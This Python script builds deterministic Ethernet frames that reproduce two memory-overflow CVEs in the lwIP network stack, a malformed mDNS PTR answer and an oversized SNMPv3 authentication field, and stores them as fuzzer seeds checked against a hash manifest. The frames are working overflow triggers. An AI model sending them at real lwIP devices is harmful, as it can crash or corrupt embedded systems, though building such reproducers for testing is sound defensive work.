"""Build small Ethernet reproducers for the two source-confirmed lwIP CVEs."""
from __future__ import annotations

import argparse
import hashlib
import json
import struct
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parent
LOCAL_MAC = bytes.fromhex("020000000001")
PEER_MAC = bytes.fromhex("020000000002")
LOCAL4 = bytes.fromhex("c0000201")
PEER4 = bytes.fromhex("c0000202")
MDNS_MAC = bytes.fromhex("01005e0000fb")


def checksum(data: bytes) -> int:
    if len(data) & 1:
        data += b"\0"
    total = sum(struct.unpack("!" + "H" * (len(data) // 2), data))
    while total >> 16:
        total = (total & 0xFFFF) + (total >> 16)
    return (~total) & 0xFFFF


def eth(kind: int, payload: bytes, destination: bytes = LOCAL_MAC) -> bytes:
    return destination + PEER_MAC + struct.pack("!H", kind) + payload


def ip4(protocol: int, payload: bytes, destination: bytes, ttl: int = 64) -> bytes:
    header = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(payload), 1, 0, ttl, protocol, 0, PEER4, destination)
    header = header[:10] + struct.pack("!H", checksum(header)) + header[12:]
    return header + payload


def udp(src_port: int, dst_port: int, payload: bytes) -> bytes:
    return struct.pack("!HHHH", src_port, dst_port, 8 + len(payload), 0) + payload


def wire_name(labels: list[str]) -> bytes:
    return b"".join(bytes([len(label)]) + label.encode("ascii") for label in labels) + b"\0"


def dns_rr(owner: bytes, kind: int, rdata: bytes) -> bytes:
    return owner + struct.pack("!HHIH", kind, 1, 120, len(rdata)) + rdata


def asn1_length(length: int) -> bytes:
    if length < 0x80:
        return bytes([length])
    if length <= 0xFF:
        return bytes([0x81, length])
    return bytes([0x82]) + struct.pack("!H", length)


def tlv(tag: int, value: bytes) -> bytes:
    return bytes([tag]) + asn1_length(len(value)) + value


def integer(value: int) -> bytes:
    if value == 0:
        encoded = b"\0"
    else:
        encoded = value.to_bytes((value.bit_length() + 7) // 8, "big")
        if encoded[0] & 0x80:
            encoded = b"\0" + encoded
    return tlv(0x02, encoded)


def mdns_reproducer() -> bytes:
    service_owner = wire_name(["_http", "_tcp", "local"])
    # An invalid DNS label forces the fallback memcpy. 300 bytes exceed the
    # 256-byte destination while remaining entirely inside the input pbuf.
    ptr_answer = dns_rr(service_owner, 12, b"\xff" * 300)
    dns = struct.pack("!HHHHHH", 0, 0x8400, 0, 1, 0, 0) + ptr_answer
    frame = eth(0x0800, ip4(17, udp(5353, 5353, dns), bytes.fromhex("e00000fb"), ttl=255), MDNS_MAC)
    return frame


def snmpv3_reproducer() -> bytes:
    header_data = tlv(0x30, integer(7) + integer(65507) + tlv(0x04, b"\0") + integer(3))
    usm_parameters = tlv(
        0x30,
        tlv(0x04, bytes.fromhex("8000000001"))
        + integer(0)
        + integer(0)
        + tlv(0x04, b"lab")
        # The 12-byte field sits inside a larger stack request object. A
        # 4096-byte value crosses the object boundary so ordinary ASan reports it.
        + tlv(0x04, b"A" * 4096)
        + tlv(0x04, b""),
    )
    security_parameters = tlv(0x04, usm_parameters)
    scoped_pdu = tlv(0x30, tlv(0x04, b"") + tlv(0x04, b"") + tlv(0xA0, integer(1) + integer(0) + integer(0) + tlv(0x30, b"")))
    message = tlv(0x30, integer(3) + header_data + security_parameters + scoped_pdu)
    frame = eth(0x0800, ip4(17, udp(54321, 161, message), LOCAL4))
    return frame


def expected() -> dict[str, bytes]:
    return {
        "mdns-cve-2026-112062-ptr-rdlen-300.bin": mdns_reproducer(),
        "snmpv3-cve-2026-8836-authparams-oversized.bin": snmpv3_reproducer(),
    }


def check() -> bool:
    seeds = expected()
    manifest_path = ROOT / "corpus-manifest.json"
    try:
        manifest = json.loads(manifest_path.read_text(encoding="utf-8"))
    except (OSError, json.JSONDecodeError) as error:
        print(f"Cannot read manifest: {error}", file=sys.stderr)
        return False
    actual = {entry["file"]: entry for entry in manifest}
    if set(actual) != set(seeds):
        print("CVE corpus manifest has missing or unexpected files", file=sys.stderr)
        return False
    for name, data in seeds.items():
        # Store each reproducer in its dedicated fuzzer directory.
        path = ROOT / "corpus" / ("mdns" if name.startswith("mdns-") else "snmpv3") / name
        entry = actual[name]
        if not path.is_file() or path.read_bytes() != data:
            print(f"CVE seed differs: {name}", file=sys.stderr)
            return False
        if entry["bytes"] != len(data) or entry["sha256"] != hashlib.sha256(data).hexdigest():
            print(f"CVE seed manifest differs: {name}", file=sys.stderr)
            return False
    expected_paths = {
        ROOT / "corpus" / ("mdns" if name.startswith("mdns-") else "snmpv3") / name
        for name in seeds
    }
    actual_paths = set((ROOT / "corpus").rglob("*.bin"))
    if actual_paths != expected_paths:
        print("CVE corpus contains missing or unexpected binary seeds", file=sys.stderr)
        return False
    return True


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--check", action="store_true", help="verify bytes and hashes without writing")
    args = parser.parse_args()
    seeds = expected()
    manifest = [
        {"file": name, "bytes": len(data), "sha256": hashlib.sha256(data).hexdigest()}
        for name, data in sorted(seeds.items())
    ]
    if args.check:
        if not check():
            return 1
        print(f"Verified {len(seeds)} deterministic CVE reproducers")
        return 0

    expected_paths = {
        ROOT / "corpus" / ("mdns" if name.startswith("mdns-") else "snmpv3") / name
        for name in seeds
    }
    for stale_path in (ROOT / "corpus").rglob("*.bin"):
        if stale_path not in expected_paths:
            stale_path.unlink()
    for name, data in seeds.items():
        subdir = "mdns" if name.startswith("mdns-") else "snmpv3"
        target = ROOT / "corpus" / subdir / name
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_bytes(data)
    (ROOT / "corpus-manifest.json").write_text(json.dumps(manifest, indent=2) + "\n", encoding="utf-8")
    print(f"Generated {len(seeds)} deterministic CVE reproducers")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
